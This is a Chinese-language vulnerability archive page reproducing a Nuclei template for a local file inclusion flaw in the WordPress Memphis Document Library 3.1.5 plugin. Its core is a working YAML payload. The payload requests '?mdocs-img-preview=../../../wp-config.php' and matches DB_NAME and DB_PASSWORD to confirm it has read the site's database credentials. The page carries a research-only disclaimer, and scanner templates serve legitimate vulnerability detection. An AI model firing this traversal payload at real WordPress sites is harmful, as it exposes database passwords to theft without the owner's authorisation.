---
title: 'wp-memphis-documents-library-lfi: WordPress Memphis Document Library 3.1.5 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Memphis Document Library 3.1.5
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-memphis-documents-library-lfi.yaml
biupoc_url: https://poc.biu.life/ti/GJTpNoWhaoUvoup5wobSkBRbwQaO2-aOkx-2CTqMt1N7um-jmyczUg28Zcrbuz9-21iwum1tHwq0EPAF9xQXyl70qQhvn5KAAHC85xX_aSI60ZFktlMuWa_U-5OnNr2eJ6-xK5N3ZX-KEgnj
references:
- https://www.exploit-db.com/exploits/39593
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/memphis-documents-library/memphis-documents-library-315-arbitrary-file-download
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-memphis-documents-library-arbitrary-file-download-3-1-5/
- https://wpscan.com/plugin/memphis-documents-library/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/memphis-documents-library
- https://github.com/andrewcy86/memphis-documents-library
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-memphis-documents-library-arbitrary-file-download-3-1-5
- https://seguridadwp.es/vulnerabilidades-wp/f2febf69-b146-4ca5-bfa9-f5477da5cd6c
- https://github.com/Akokonunes/Private-Nuclei-Templates
- https://really-simple-ssl.com/vulnerability/99d2cf5f-3702-4beb-8769-becbd8a12add/
---

# wp-memphis-documents-library-lfi: WordPress Memphis Document Library 3.1.5 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GJTpNoWhaoUvoup5wobSkBRbwQaO2-aOkx-2CTqMt1N7um-jmyczUg28Zcrbuz9-21iwum1tHwq0EPAF9xQXyl70qQhvn5KAAHC85xX_aSI60ZFktlMuWa_U-5OnNr2eJ6-xK5N3ZX-KEgnj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Memphis Document Library 3.1.5
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Memphis Document Library 3.1.5 is vulnerable to local file inclusion.

## PoC

```yaml
id: wp-memphis-documents-library-lfi

info:
  name: WordPress Memphis Document Library 3.1.5 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: WordPress Memphis Document Library 3.1.5 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/39593
    - https://wpscan.com/vulnerability/53999c06-05ca-44f1-b713-1e4d6b4a3f9f
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: wpscan,wordpress,wp-plugin,lfi,edb,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/mdocs-posts/?mdocs-img-preview=../../../wp-config.php'
      - '{{BaseURL}}/?mdocs-img-preview=../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450220500071f640d74f20ece87129225e5b3fd03f4ca9aaba1b658e6c1eaa7675a4d0022100ce7768edcee87b1b60204382202ac68a591aeee6c3eced235fd8f5ed7e19d17e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-memphis-documents-library-lfi-wordpress-memphis-document-library-3-1-5-local-file-inclu.yaml`](../../pocs/2025/2025_wp-memphis-documents-library-lfi-wordpress-memphis-document-library-3-1-5-local-file-inclu.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-memphis-documents-library-lfi.yaml
- https://www.exploit-db.com/exploits/39593
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/memphis-documents-library/memphis-documents-library-315-arbitrary-file-download
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-memphis-documents-library-arbitrary-file-download-3-1-5/
- https://wpscan.com/plugin/memphis-documents-library/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/memphis-documents-library
- https://github.com/andrewcy86/memphis-documents-library
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-memphis-documents-library-arbitrary-file-download-3-1-5
- https://seguridadwp.es/vulnerabilidades-wp/f2febf69-b146-4ca5-bfa9-f5477da5cd6c
- https://github.com/Akokonunes/Private-Nuclei-Templates
- https://really-simple-ssl.com/vulnerability/99d2cf5f-3702-4beb-8769-becbd8a12add/
